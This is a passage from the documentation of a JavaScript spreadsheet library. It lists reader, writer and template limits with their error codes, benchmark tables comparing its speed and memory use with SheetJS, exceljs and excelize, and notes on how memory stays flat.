| Different pictures | 10,000 | `maxImageFiles` | `TOO_MANY_IMAGE_FILES` |
| Bytes of the different pictures | 1 GiB, at most 4,000,000,000 | `maxImageTotalBytes` | `IMAGE_TOTAL_TOO_LARGE` |
| **Charts** | | | |
| Series in a chart | 255. A pie chart has exactly 1. | fixed | `TOO_MANY_SERIES` |
| Charts | 64 on a sheet, 4,096 in a workbook | fixed | `TOO_MANY_CHARTS` |
| Chart size | 1 to 65,535 pixels | `width`, `height` | `BAD_OPTION` |
| Title texts | 255 characters | fixed | `BAD_OPTION` |
| Stored `{ key }` names of finished sheets | 1,048,576 units (length + 32 each) | fixed | `BAD_RANGE` |
| **Reader, all formats** | | | |
| Source size | no limit | `maxSourceBytes` | `LIMIT` |
| Bytes inflated or read | no limit | `maxUncompressedBytes` | `LIMIT` |
| Bytes of transcoded text (UTF-16 and multi-byte HTML and SpreadsheetML) | The conversion counts the source bytes one time. The pre-pass and each `rows()` call count the UTF-8 bytes that they read from the temporary file. For one open and one full read, the worst case is 7 times the source size. | `maxUncompressedBytes` | `LIMIT` |
| Temporary UTF-8 file of transcoded text | 3 times the source size, plus 3 bytes. About 1.5 times for Japanese, Chinese and Korean text. | fixed | |
| Text given out | 1,073,741,824 | `maxTextChars` | `LIMIT` |
| Cell slots given out | 500,000,000 | `maxCells` | `LIMIT` |
| Rows that `toArray()` collects | 100,000 | `maxRows` of `toArray` (1 to 1,048,576) | `LIMIT`, and the reader closes the source |
| Shared strings | 256 MiB | `maxSharedStringBytes` | `LIMIT` |
| Password | 1 to 255 UTF-16 units | fixed | `TypeError` |
| Size of an export with a password, before the encryption | 2,097,152,000 bytes | fixed | `LIMIT` |
| Key rounds of an encrypted `.xlsx` file | 1,000,000 | fixed | `LIMIT` |
| `EncryptionInfo` stream of an encrypted `.xlsx` file | 65,536 bytes | fixed | `LIMIT` |
| Key encryptors of an encrypted `.xlsx` file | 16 | fixed | `LIMIT` |
| Cell styles, number formats (`.xlsx`) | 1,000,000, 65,536 | fixed | `LIMIT` |
| Sheets, relationships | 4,096, 8,192 | fixed | `LIMIT` |
| Sheet name, relationship attribute | 1,024 characters, 4,096 characters | fixed | `LIMIT` |
| Zip entries | 20,000 | fixed | `LIMIT` |
| XML token | 1,048,576 characters | fixed | `LIMIT` |
| XML nesting | 256 levels | fixed | `LIMIT` |
| Namespace declarations of a template part | 1,024 in one element, 1,024 in scope together | fixed | `LIMIT` |
| One row | 16,384 cells, 33,554,432 characters (64 MiB) | fixed | `LIMIT` |
| Row queue | 1,048,576 cell slots (8 MiB), 4,194,304 characters | fixed (pause, not error) | The parser pauses. |
| Shared formula masters | 65,536, 32 MiB | fixed | `LIMIT` |
| Formula text | 8,192 (`.xlsx`), 32,768 (SpreadsheetML R1C1) | fixed | `LIMIT` |
| **Reader, `.xls`** | | | |
| Sheet size | 65,536 rows, 256 columns | format | `BAD_XLS` |
| FAT in memory | 8 MiB, else one cached sector | fixed | |
| FAT sectors, directory entries | 65,536, 65,536 | fixed | `BAD_XLS` or `LIMIT` |
| One record | 8,224 bytes | fixed | `BAD_XLS` |
| Sort window | 1,024 rows (256 cells each), 33,554,432 characters | fixed | `UNSUPPORTED` |
| Nested substreams | 16 levels | fixed | |
| **Reader, `.ods`** | | | |
| Sheets, sheet name | 4,096, 1,024 characters | fixed | `LIMIT` |
| Text of one cell, one tag | 1,048,576 characters | fixed | `LIMIT` |
| Hidden table styles | 65,536 names, 4,194,304 characters together | fixed | `LIMIT` |
| Cell styles, number formats, for each of `content.xml` and `styles.xml` | 131,072, 65,536 | fixed | `LIMIT`, at the first read of rows. No limit with `dates: false`. |
| Names of cell styles and number formats | 1,024 characters for one name, 4,194,304 characters together | fixed | The reader ignores a longer name. Past the total, `LIMIT` as above. |
| Temporary file for many sheets | 4 GiB | fixed | `LIMIT` |
| **Reader, HTML, SpreadsheetML, tab text** | | | |
| Format detection, UTF-8 detection | 4,096 bytes, 65,536 bytes | fixed | |
| Text encoding label | 40 characters | fixed | `UNSUPPORTED` or `TypeError` |
| Sheets (tables or worksheets) | 4,096 | fixed | `LIMIT` |
| SpreadsheetML sheet name, date styles | 1,024 characters, 65,536 (id of 64 characters at most) | fixed | `LIMIT` |
| CSS classes, `<style>` text | 4,096, 1,048,576 characters | fixed | |
| Tag with attributes (`<td>`, `<th>`, `<meta>`), tag name | 1,048,576, 256 characters | fixed | `LIMIT` |
| Attributes of a tag | 1,024 (XML), 256 (HTML) | fixed | `LIMIT` |
| Text of a cell | 1,048,576 characters | fixed | `LIMIT` |
| Open tables | 16 levels | fixed | `LIMIT` |
| `colspan`, `rowspan` | 1,000, 65,534 | fixed | The span stops. |
| `ss:Parent` chain | 16 steps | fixed | |
| **Templates** | | | |
| Template source | 64 MiB | `maxSourceBytes` | `LIMIT` |
| Inflated bytes in one pass (open, and each fill) | 256 MiB | `maxUncompressedBytes` | `LIMIT` |
| Zip entries in the template | 20,000 | fixed | `LIMIT` |
| Content type overrides | 40,000 | fixed | `LIMIT` |
| `{{key}}` cells in the workbook | 16,384 | fixed | `LIMIT` |
| Key of a marker | 255 characters | fixed | Not a marker |
| Areas | 64 | fixed | `LIMIT` |
| Text in the area row (formulas, constants, keys) | 1,048,576 characters | fixed | `LIMIT` |
| Style text of the area row that the library keeps (`alignment` and `protection` elements) | 1,048,576 characters | fixed | `LIMIT` |
| Cell styles of the template | 65,490 | fixed | `LIMIT` |
| Custom number formats of the template | 65,536 | fixed | `LIMIT` |
| Columns of a table | 16,384 | fixed | `LIMIT` |
| One XML token of a template part (for example the text of a formula) | 1,048,576 characters | fixed | `LIMIT` |
| Text, comments and processing instructions between a cell tag and its formula, when the cell has a cached value type | 4,194,304 characters | fixed | `LIMIT` |
| Hidden names for formulas that depend on the rows | 65,536 | fixed | `LIMIT` |
| Formula text, also after the rows move. This includes defined names, charts and tables, and the check is at `openTemplate`. | 8,192 characters | fixed | `LIMIT` |
| Shared formula masters that are open at one time in a sheet with an area | 65,536, 32 MiB | fixed | `LIMIT` |
| Characters that the library adds to one sheet when it gives each cell of a shared formula its own formula | `maxUncompressedBytes` (256 MiB) | `maxUncompressedBytes` | `LIMIT` |
| Hyperlink ranges that the library tracks for the rows that leave the sheet | 100,000 | fixed | Past it, the `hyperlinks` element stays. |
| Table or extension range that lies below the last row after the rows move | 1,048,576 rows | fixed | `LIMIT` |
| Merged cells in each sheet, with the repeated merges | 1,048,576 | fixed | `WorkbookLimitError` |
| Rows in the sheet with the areas | 1,048,576 | `maxRows` | `SheetRowLimitError` |
| Cells that `writeChunk` of a template writer makes | 500,000,000 | `maxHtmlCells` | `WorkbookLimitError` `LIMIT` |
| **Conversions** | | | |
| CSV field | 32,767 characters | fixed | `FIELD_TOO_LONG` (also for an unclosed quote) |
| CSV record | 16,384 fields, 33,554,432 characters | fixed | `TOO_MANY_FIELDS`, `RECORD_TOO_LARGE` |
| CSV delimiter detection | the first 64 KiB | fixed | |
| JSON object | 16 MiB, 1,048,576 values (each `{`, `[` and `,` outside a string), 64 levels | `maxRecordBytes` | `RECORD_TOO_LARGE`, `TOO_DEEP` |

- A row with "fixed" in the third column has an Excel limit. Excel cannot open a file past it.
- Set the four `max...` reader options on a server. See [Read files from users](#read-files-from-users).
- A workbook limit of pictures always causes an `ImageError`, also when `onImageError` is `'skip'`.
- The reader of this library opens a zip file with 20,000 entries at most. Each different image, each sheet, each sheet with pictures and each chart use entries. The writer stops with `TOO_MANY_ENTRIES` before it makes a file that the reader cannot open. `TOO_MANY_CHARTS` stops the writer before that limit, and `addSheet` throws `WorkbookLimitError` when the file would have more entries.
- A row that has a cell in the last column has 16,384 slots. The time to give out a row follows the number of slots, not the size of the input.

## Performance

The tables come from two benchmark runs of version 0.27.0 on the same bench box. One run made the write tables, and one run made the read tables. The reader code is the same in both.

| Item | Value |
|---|---|
| Container | Docker, 1 CPU, 2 GB memory limit, no swap |
| Runtimes | Node.js 26.15.0, Bun 1.4.5 |
| Runs | The median of 5 runs for each case |
| Other libraries | SheetJS (`xlsx`) 0.20.3, `exceljs` 4.4.0, `xlsx-js-style` 1.2.0 |

The runs also used a container with 2 CPUs. The tables show only the results for 1 CPU. With 2 CPUs, this library does not get faster, and it uses more CPU time. For example, Node.js writes 1,000,000 rows in 14.5 s, and the CPU time is 16.4 s. The `exceljs` streaming writer needs 14.3 s and 16.7 s for the same file.

The columns:

- **Time** is the wall time of the action.
- **CPU** is the user and system time of the container.
- **Peak RSS** is the largest memory use of the process.
- **Out of memory at 2 GB** means that the memory limit stopped the process.

The data is simple, and your results can be different. The scripts are in `bench/compare`. See [Run the benchmarks](#run-the-benchmarks).

### Write speed

Each row has 5 columns (a number, two texts, an amount and a status). This library always writes a style (border and alignment) on each cell. The other libraries in the first table write no styles.

**Without styles.**

| Rows | Library | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| 100,000 | **@faber-eng/xlsx-tools** | 1.65 s | 1.71 s | 118 MB | 1.86 s | 1.89 s | 69 MB |
| 100,000 | SheetJS `xlsx` | 4.13 s | 4.24 s | 340 MB | 3.79 s | 3.84 s | 380 MB |
| 100,000 | `exceljs` streaming writer | 2.03 s | 2.10 s | 146 MB | 2.33 s | 2.35 s | 124 MB |
| 1,000,000 | **@faber-eng/xlsx-tools** | 12.0 s | 12.0 s | 123 MB | 13.2 s | 13.2 s | 69 MB |
| 1,000,000 | SheetJS `xlsx` | out of memory at 2 GB | | | out of memory at 2 GB | | |
| 1,000,000 | `exceljs` streaming writer | 12.0 s | 12.0 s | 417 MB | 14.0 s | 14.1 s | 545 MB |

**With styles.** Each library writes a fill, a border and an alignment on each cell.

| Rows | Library | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| 100,000 | **@faber-eng/xlsx-tools** | 1.98 s | 2.03 s | 114 MB | 2.64 s | 2.61 s | 70 MB |
| 100,000 | `xlsx-js-style` (SheetJS with styles) | 7.47 s | 7.55 s | 317 MB | 5.39 s | 5.45 s | 454 MB |
| 100,000 | `exceljs` streaming writer | 2.81 s | 2.87 s | 150 MB | 3.01 s | 3.03 s | 127 MB |
| 1,000,000 | **@faber-eng/xlsx-tools** | 15.5 s | 15.5 s | 125 MB | 17.6 s | 17.6 s | 71 MB |
| 1,000,000 | `xlsx-js-style` (SheetJS with styles) | out of memory at 2 GB | | | out of memory at 2 GB | | |
| 1,000,000 | `exceljs` streaming writer | 17.1 s | 17.2 s | 457 MB | 17.5 s | 17.6 s | 572 MB |

For 1,000,000 rows, this library and the `exceljs` streaming writer use about the same time and CPU time. With Node.js and no styles, the CPU time is 12.0 s against 12.0 s. The difference is in the memory: the peak RSS is 123 MB against 417 MB. With Bun it is 69 MB against 545 MB.

### Load time

`require` and `import` load only the code that writes files. The code that reads files, fills templates or converts files loads at the first call of its function, one time for each process. The code for encrypted output loads at the first export with a password.

- **Servers:** the first call loads its code in one step, and the event loop waits for it. With 1 CPU, we measured a wait of 47 ms for `readRows` and 65 ms for `openTemplate` (medians). Some waits were above 100 ms. The example below does this load before the first request.
- **Access to the package:** these functions need the files of the package at their first call. If your program loses this access after its start, make the first call before that. Examples are `chroot`, the permission model of Node.js, and an update of the package while the program runs.
- **Bundlers:** each load has a fixed path in the code, so a bundler puts all files into the bundle.

```ts
import { openTemplate } from '@faber-eng/xlsx-tools'

// At the start of a server: load the code that reads files and fills templates.
await openTemplate(Buffer.alloc(0)).catch(() => undefined)
```

The call fails, because the source is empty, and `catch` ignores this error. A program that only reads files can use `openWorkbook(Buffer.alloc(0))` in the same way. A conversion loads a few more small files at its first call. The first `.ods` file does the same.

### Compression and the event loop

By default, `createXlsxWriter` compresses each chunk of the sheet on the main thread. Each chunk of 64 KiB takes a few milliseconds, and the event loop cannot do other work in that time. This is the best choice for scripts and for a process that runs one export at a time. It also uses the least CPU time.

Set `backgroundCompression: true` to compress in a zlib stream. The option works in `createXlsxWriter`, `csvToXlsx`, `jsonToXlsx` and `xlsToXlsx`, and in `convert` and `convertToFile` when the output is a file. The work then runs in the thread pool of libuv. The event loop stays free for other work, for example the requests of a server. Use it for a server where many exports run in one process. Use it when the delay of the event loop is important. On Node.js, the delay of the event loop is about 4 times lower with 4 exports at the same time. The p99 is 36 ms, and 158 ms with the default. The option has costs:

- The CPU time is higher when the process has 2 or more CPUs. With 2 CPUs, it was 33% to 42% more than the default. With 1 CPU, there was no extra cost.
- On Bun, there is no clear gain.
- The file is about 6% smaller, because the stream has no flush after each chunk. The bytes of the file are different.

```ts
const writer = createXlsxWriter(response, { backgroundCompression: true })
```

`createStreamProcessor` and `convert` to a buffer always use the sync compression, because their calls cannot wait. `convert` and `convertToFile` with a file path take the option in their options.

This library can write and read 1,000,000 rows when Node.js has only 48 MB of memory for JavaScript objects (`--max-old-space-size=48`). The tests check this.

### Read speed

#### Read speed of .xlsx files

The input has 5 columns. The first table uses a file with shared strings, as Excel saves it. Each row has 2 different strings, so the file has about 2,000,000 different strings. The second table uses a file from the writer of this library (text in the cells, no shared strings).

Input with shared strings:

| Rows | Runner | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| 100,000 | `readRows` (this library) | 1.60 s | 1.67 s | 91 MB | 1.32 s | 1.35 s | 74 MB |
| 100,000 | `exceljs` streaming reader | 6.36 s | 6.43 s | 152 MB | 5.83 s | 5.73 s | 157 MB |
| 100,000 | `exceljs` `readFile` | 8.46 s | 8.55 s | 365 MB | 6.75 s | 6.81 s | 472 MB |
| 100,000 | SheetJS `readFile` | 6.87 s | 6.97 s | 275 MB | 5.66 s | 5.71 s | 434 MB |
| 1,000,000 | `readRows` (this library) | 11.6 s | 11.6 s | 154 MB | 8.00 s | 8.03 s | 177 MB |
| 1,000,000 | `exceljs` streaming reader | 51.4 s | 51.5 s | 411 MB | 43.2 s | 43.3 s | 628 MB |
| 1,000,000 | `exceljs` `readFile` | out of memory at 2 GB | | | out of memory at 2 GB | | |
| 1,000,000 | SheetJS `readFile` | out of memory at 2 GB | | | out of memory at 2 GB | | |

Input without shared strings:

| Rows | Runner | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| 100,000 | `readRows` (this library) | 1.62 s | 1.68 s | 83 MB | 1.34 s | 1.37 s | 65 MB |
| 100,000 | `exceljs` streaming reader | 7.46 s | 7.58 s | 119 MB | 6.67 s | 6.68 s | 105 MB |
| 100,000 | `exceljs` `readFile` | 8.35 s | 8.45 s | 402 MB | 6.56 s | 6.65 s | 455 MB |
| 100,000 | SheetJS `readFile` | 7.33 s | 7.33 s | 301 MB | 6.41 s | 6.48 s | 493 MB |
| 1,000,000 | `readRows` (this library) | 12.3 s | 12.3 s | 99 MB | 9.99 s | 10.0 s | 67 MB |
| 1,000,000 | `exceljs` streaming reader | 62.0 s | 61.8 s | 122 MB | 56.8 s | 56.8 s | 105 MB |
| 1,000,000 | `exceljs` `readFile` | out of memory at 2 GB | | | out of memory at 2 GB | | |
| 1,000,000 | SheetJS `readFile` | out of memory at 2 GB | | | out of memory at 2 GB | | |

The peak RSS of `readRows` changes little for 10 times more rows. The heap after a garbage collection does not grow: the memory test checks this. With shared strings, the table of different strings grows the peak RSS. That growth stops at the limit `maxSharedStringBytes`.

#### Read speed of .xls files

An `.xls` sheet has 65,536 rows, so the large case has 16 sheets (1,048,576 rows). The input has text in the cells (LABEL records). `exceljs` does not read `.xls` files.

| Input | Runner | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| 1 sheet | `openWorkbook` and `rows` (this library) | 0.47 s | 0.54 s | 80 MB | 0.40 s | 0.45 s | 62 MB |
| 1 sheet | SheetJS `readFile` | 3.95 s | 4.01 s | 337 MB | 2.78 s | 2.82 s | 228 MB |
| 1 sheet | SheetJS with `dense: true` | 2.51 s | 2.61 s | 309 MB | 1.74 s | 1.79 s | 192 MB |
| 16 sheets | `openWorkbook` and `rows` (this library) | 2.99 s | 3.05 s | 99 MB | 2.05 s | 2.07 s | 69 MB |
| 16 sheets | SheetJS `readFile` | out of memory at 2 GB | | | 45.4 s | 45.3 s | 1,358 MB |
| 16 sheets | SheetJS with `dense: true` | out of memory at 2 GB | | | 33.5 s | 33.7 s | 1,576 MB |

An `.xls` file with shared strings (one sheet of 65,536 rows):

| Runner | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|
| `openWorkbook` and `rows` (this library) | 0.47 s | 0.55 s | 86 MB | 0.59 s | 0.62 s | 70 MB |
| SheetJS `readFile` | 5.86 s | 5.95 s | 349 MB | 3.16 s | 3.20 s | 248 MB |
| SheetJS with `dense: true` | 4.50 s | 4.60 s | 325 MB | 2.06 s | 2.10 s | 226 MB |

#### Read speed of .ods files

Each input has 10,000,000 cells: text and numbers in 10 columns. The part `content.xml` has approximately 1.4 GB in each `.ods` file. This run is of version 0.31.0 on the same bench box: 1 CPU, 2 GB of memory, Node.js 26, the median of 5 rounds.

| Input | Action | Node.js time | CPU | Peak RSS |
|---|---|---|---|---|
| `.ods`, 1 sheet of 1,000,000 rows | Open | 11.3 s | 11.1 s | 100 MB |
| `.ods`, 1 sheet of 1,000,000 rows | Open and read all rows | 47.4 s | 47.3 s | 105 MB |
| `.ods`, 20 sheets of 50,000 rows | Open and read the last sheet | 14.6 s | 14.6 s | 158 MB |
| `.ods`, 20 sheets of 50,000 rows | Open and read all sheets | 56.4 s | 55.7 s | 163 MB |
| The cells of the first file as SpreadsheetML | Open and read all rows | 18.6 s | 18.3 s | 89 MB |

An `.ods` file has no list of its sheets, so the open reads all of `content.xml` one time. The time of the open grows with the size of the file, also when you read only the first rows. The memory does not grow with the number of rows. The same cells in `.ods` need approximately 2.6 times the CPU time of SpreadsheetML. An `.xlsx` file has a list of its sheets, so its open does not read the rows.

#### Read speed of HTML and SpreadsheetML

The input has 1,048,576 rows of 10 cells (text, numbers, a date and a boolean).

| Format | Runner | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| HTML | `readRows` (this library) | 20.4 s | 20.4 s | 97 MB | 17.8 s | 17.5 s | 71 MB |
| HTML | SheetJS `readFile` | out of memory at 2 GB | | | out of memory at 2 GB | | |
| HTML | SheetJS with `dense: true` | out of memory at 2 GB | | | out of memory at 2 GB | | |
| SpreadsheetML | `readRows` (this library) | 23.4 s | 23.3 s | 97 MB | 19.2 s | 19.0 s | 69 MB |
| SpreadsheetML | SheetJS `readFile` | string length error | | | out of memory at 2 GB | | |
| SpreadsheetML | SheetJS with `dense: true` | string length error | | | timed out at 600 s | | |

SheetJS reads the whole file into one JavaScript string. V8 does not make a string of more than about 512 MB. `exceljs` does not read these formats.

#### Read speed of formulas

The reader gives the formula text and the result of each formula cell with `formulas: true`. The speed does not change without the option. The table has the write of the file, and the read of a file with plain formulas and of a file with shared formulas.

| Rows | Action | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| 100,000 | Write | 2.67 s | 2.74 s | 118 MB | 2.95 s | 2.96 s | 70 MB |
| 100,000 | Read, plain formulas | 1.69 s | 1.79 s | 82 MB | 1.48 s | 1.49 s | 67 MB |
| 100,000 | Read, shared formulas | 1.84 s | 1.89 s | 86 MB | 1.75 s | 1.77 s | 67 MB |
| 1,000,000 | Write | 25.4 s | 25.3 s | 125 MB | 22.6 s | 22.6 s | 70 MB |
| 1,000,000 | Read, plain formulas | 13.4 s | 13.4 s | 98 MB | 11.1 s | 11.1 s | 67 MB |
| 1,000,000 | Read, shared formulas | 14.0 s | 14.1 s | 104 MB | 13.2 s | 13.3 s | 67 MB |

### Convert speed

The input has 5 columns. The script is [`bench/compare/convert.js`](https://github.com/faber-eng/xlsx-tools/blob/main/bench/compare/convert.js).

| Conversion | Rows | Library | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|---|
| `.xlsx` to CSV | 100,000 | **@faber-eng/xlsx-tools** | 1.94 s | 2.03 s | 101 MB | 2.12 s | 2.15 s | 69 MB |
| `.xlsx` to CSV | 100,000 | SheetJS `readFile` and `sheet_to_csv` | 6.92 s | 7.07 s | 304 MB | 6.82 s | 6.88 s | 503 MB |
| `.xlsx` to CSV | 1,000,000 | **@faber-eng/xlsx-tools** | 14.8 s | 14.9 s | 107 MB | 15.2 s | 15.2 s | 71 MB |
| `.xlsx` to CSV | 1,000,000 | SheetJS `readFile` and `sheet_to_csv` | 105.6 s | 105.8 s | 1,563 MB | out of memory at 2 GB | | |
| CSV to `.xlsx` | 100,000 | **@faber-eng/xlsx-tools** | 1.80 s | 1.87 s | 112 MB | 1.93 s | 1.96 s | 71 MB |
| CSV to `.xlsx` | 100,000 | SheetJS `readFile` and `writeFile` | 5.54 s | 5.71 s | 368 MB | 5.11 s | 5.17 s | 440 MB |
| CSV to `.xlsx` | 1,000,000 | **@faber-eng/xlsx-tools** | 13.2 s | 13.3 s | 117 MB | 13.7 s | 13.7 s | 70 MB |
| CSV to `.xlsx` | 1,000,000 | SheetJS `readFile` and `writeFile` | out of memory at 2 GB | | | out of memory at 2 GB | | |
| `.xlsx` to NDJSON | 100,000 | **@faber-eng/xlsx-tools** | 2.21 s | 2.28 s | 102 MB | 2.07 s | 2.10 s | 69 MB |
| `.xlsx` to NDJSON | 1,000,000 | **@faber-eng/xlsx-tools** | 15.9 s | 15.9 s | 106 MB | 16.9 s | 17.0 s | 70 MB |
| NDJSON to `.xlsx` | 100,000 | **@faber-eng/xlsx-tools** | 2.04 s | 2.11 s | 112 MB | 2.03 s | 2.06 s | 70 MB |
| NDJSON to `.xlsx` | 1,000,000 | **@faber-eng/xlsx-tools** | 15.0 s | 15.1 s | 114 MB | 16.6 s | 16.5 s | 69 MB |

The memory test ([`test/convert-memory.test.ts`](https://github.com/faber-eng/xlsx-tools/blob/main/test/convert-memory.test.ts)) converts 200,000 rows in each of the 4 directions with `--max-old-space-size=48`, with a fast and with a slow destination. The heap after a full garbage collection stays between 6 and 8 MB from the first sample to the last. In the test with a slow destination, the destination stops for 400 ms, and the source produces at most 500 more rows in this time.

### Pictures and charts

**Pictures.** Each row has a number, a text and a picture. The file has 10,000 different pictures. The table compares the same rows with and without pictures. See `bench/images.ts`.

| Rows | File | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| 100,000 | Without pictures | 0.81 s | 1.00 s | 142 MB | 0.96 s | 1.11 s | 126 MB |
| 100,000 | With pictures | 4.92 s | 5.16 s | 164 MB | 3.67 s | 3.91 s | 141 MB |
| 1,000,000 | Without pictures | 5.49 s | 5.73 s | 150 MB | 5.26 s | 5.43 s | 154 MB |
| 1,000,000 | With pictures | 18.5 s | 18.7 s | 184 MB | 15.3 s | 14.8 s | 176 MB |

The memory test writes 200,000 rows with 20,000 pictures with a heap limit of 48 MB.

**Charts.** Each row has a number, a text and two numbers. The file with charts has 4 charts (column, line, bar and pie).

| Rows | File | Node.js time | CPU | Peak RSS | Bun time | CPU | Peak RSS |
|---|---|---|---|---|---|---|---|
| 100,000 | Without charts | 1.12 s | 1.26 s | 112 MB | 1.25 s | 1.40 s | 68 MB |
| 100,000 | With 4 charts | 1.02 s | 1.19 s | 114 MB | 1.26 s | 1.38 s | 68 MB |
| 1,000,000 | Without charts | 8.28 s | 8.46 s | 123 MB | 9.35 s | 9.48 s | 68 MB |
| 1,000,000 | With 4 charts | 8.28 s | 8.46 s | 119 MB | 9.27 s | 9.43 s | 68 MB |

The charts add no time and no memory that the run can measure. A test with 1,000,000 rows and 4 charts runs with a 48 MB heap.

### Template fill speed

This run compares the template fill with other libraries that can fill an existing file. It ran on the bench box on 2026-12-20 with version 0.28.2: Docker, 1 CPU, 2 GB of memory, no swap, the median of 5 rounds. This library ran on Node.js 26. `excelize` is a Go program.

The template has a header row, one data row with formulas and a totals row with `SUM` below the data. It also has a date format, a table and a chart. Each cell shows the wall time, the CPU time and the peak RSS of the process. The wall time does not include the start of Node.js or of the Go program. The CPU time and the RSS include the whole process.

| Rows | `writeRows` | `writeObjects` | `excelize` 2.11.1 (Go) | `exceljs` 4.4.0 | `xlsx-template` 1.4.7 |
|---|---|---|---|---|---|
| 10,000 | 0.46 s / 0.67 s / 85 MB | 0.48 s / 0.69 s / 87 MB | 0.37 s / 0.39 s / 66 MB | 1.35 s / 2.08 s / 164 MB | 1.43 s / 1.61 s / 152 MB |
| 100,000 | 1.78 s / 2.11 s / 117 MB | 1.84 s / 2.01 s / 116 MB | 3.40 s / 3.44 s / 550 MB | 8.93 s / 9.35 s / 637 MB | 10.18 s / 10.42 s / 668 MB |
| 1,000,000 | 14.39 s / 14.12 s / 121 MB | 14.09 s / 14.20 s / 125 MB | out of memory | out of memory | out of memory |

What the results show:

- At 100,000 rows, this library uses 1.6 times less CPU time than `excelize` and 4.4 times less than `exceljs`. Its peak RSS is about one fifth.
- Only this library completes 1,000,000 rows in 2 GB with these fills. The other libraries ran out of memory in 5 of 5 rounds.
- The peak RSS stays almost flat from 100,000 to 1,000,000 rows: 117 to 121 MB with `writeRows`, 116 to 125 MB with `writeObjects`.
- At 10,000 rows, `excelize` uses less CPU time (0.39 s against 0.67 s) and less memory (66 MB against 85 MB).

What each fill keeps, with the documented APIs that the run used:

| Library | Keeps | Breaks |
|---|---|---|
| This library | the values, the formulas of each row, the totals range, the styles and the date format, the table range, the chart series | nothing |
| `excelize` | the values, the formulas, the totals range, the styles, the table (dropped and added again) | the chart range does not grow. `excelize` has no API to change the range of an existing chart. |
| `exceljs` | the values, the formulas, the totals range, the styles | the table range does not grow. The chart is gone, because `exceljs` drops charts when it reads a file. |
| `xlsx-template` | the values, the table range | formulas only on the first row, the totals do not grow, no styles on the new rows, the chart range does not grow |

The fills: `exceljs` used `duplicateRow` in chunks of 10,000 rows. `excelize` used `InsertRows`, `SetSheetRow`, one `SetCellStyle` for each column and one shared formula. The `excelize` stream writer cannot keep a template. `xlsx-template` uses its own placeholder syntax, so its template file is different by design.

### Read these results with care

- When writing, `exceljs` uses about the same time and CPU time as this library. The difference is in the memory: for 1,000,000 rows, this library uses 3 to 8 times less.
- When reading, this library uses 4 to 6 times less CPU time than the `exceljs` streaming reader.
- `exceljs` can do more than this library, for example the read of cell comments and more types of conditional formatting.
- This is one run on one setup. The data is simple. Your results can be different.

### How memory stays flat

Memory stays flat for any number of rows when you obey these rules:

1. `await` each call. The writer also runs calls in order when you do not use `await`, but then your rows wait in memory.
2. Send rows in pages, for example 1,000 rows for each call. In one call, the writer waits for a slow output after each 256 rows. But all rows of one call, or the HTML of one `writeChunk`, stay in memory until the call is complete.
3. Set `columnWidths` or `columns` for very long text, or set `autoWidth: false`. Without fixed widths, the writer keeps the first 1,000 rows in memory to calculate the widths. It keeps 131,072 cells or 1,048,576 characters of text at most.
4. Keep the number of different styles low. The writer keeps each different style in memory until the end. The limit is 65,490 styles.
5. Call `abort(error)` when something fails. An old file at the path does not change. An output stream gets the error.

These parts of memory do not grow with the number of rows:

- The compressed output: one zlib stream of about 100 KB, with `backgroundCompression: true`. At most 128 KiB of XML waits for the stream, plus the XML of the row that the writer is writing.
- The data for each column.
- The data of each complete sheet.

These parts grow, but they have a hard limit:

- Merged cells, until the end of the sheet. Each uses 12 bytes, with 1,048,576 at most (12.6 MB).
- Different styles, until the end of the file. There are 65,490 at most.

These parts stay small: dropdown lists use one entry for each column. An entry has 255 characters at most, and a sheet has 16,384 columns at most.

Links do not use memory. Each link is a `HYPERLINK` formula in its own cell, and the writer writes it at once.

The tests in [`test/memory-safety.test.ts`](https://github.com/faber-eng/xlsx-tools/blob/main/test/memory-safety.test.ts) check each rule. 5,000 exports in one process, with 1 of each 3 exports stopped by `abort`, keep the same heap size.

### Memory of the writer

| What | Size |
|---|---|
| Compressed output | With `backgroundCompression: true`, one zlib stream for the open sheet (about 100 KB). At most 128 KiB of XML waits for the stream, plus the XML of the row that the writer is writing. |
| XML of one long row | Pieces of 256 KiB go to the zip. |
| Width sample | 25 MB at most, until the writer knows the widths. |
| Merged cells | 12 bytes for each merged cell, until the end of the sheet. 12.6 MB for 1,048,576 merged cells. |
| Different styles | One entry for each style, until the end of the file. |
| Dropdown lists | One entry for each column. |
| Array formula ranges | One number for each column, 256 KiB at most. |
| Links | None. Each link is a `HYPERLINK` formula in its own cell. |
| Pictures | No image bytes. Each different picture goes one time to a temporary file with the mode `0600`. SHA-256 finds equal images. The anchors of one sheet go to a second temporary file. The writer removes the files when the export ends, stops or fails. `tempDir` sets the folder. A workbook without pictures makes no temporary file. |
| Charts | A small description for each chart, until its sheet closes. |
| Password | 64 KiB for the segments and 64 KiB for the copy at the end. The package goes to a temporary file, and the disk needs two times the size of the file. |

### Memory of the reader

The reader holds one block of 64 KiB of the sheet and the rows of that block. The reader takes the next block when your loop asks for the next row, so a slow loop does not make a queue. These parts stay in memory until the sheet or the file ends. Each has a size and a hard limit. The limits are in [Limits](#limits). Past a limit, the reader stops with an `XlsxReadError`.

| What | Size |
|---|---|
| Shared strings, until `close()` (for `readRows`: until the loop ends) | 2 bytes for each character and 6 bytes for each string, counted. About 53 bytes for each string of 60 characters, measured |
| Cell styles | 1 byte for each style |
| Zip directory | about 114 bytes for each entry (20,000 entries use 2.3 MB) |
| Sheet list and relationships | small |
| One XML token (text, attribute) | kept only when incomplete at the end of a block |
| One row | the cells of the row |
| Row queue | the rows of one block. The reader pauses the parser when the rows hold 1,048,576 cell slots (8 MiB). A row with a cell in the last column cannot fill the memory |
| One zip entry | none: inflated in blocks |

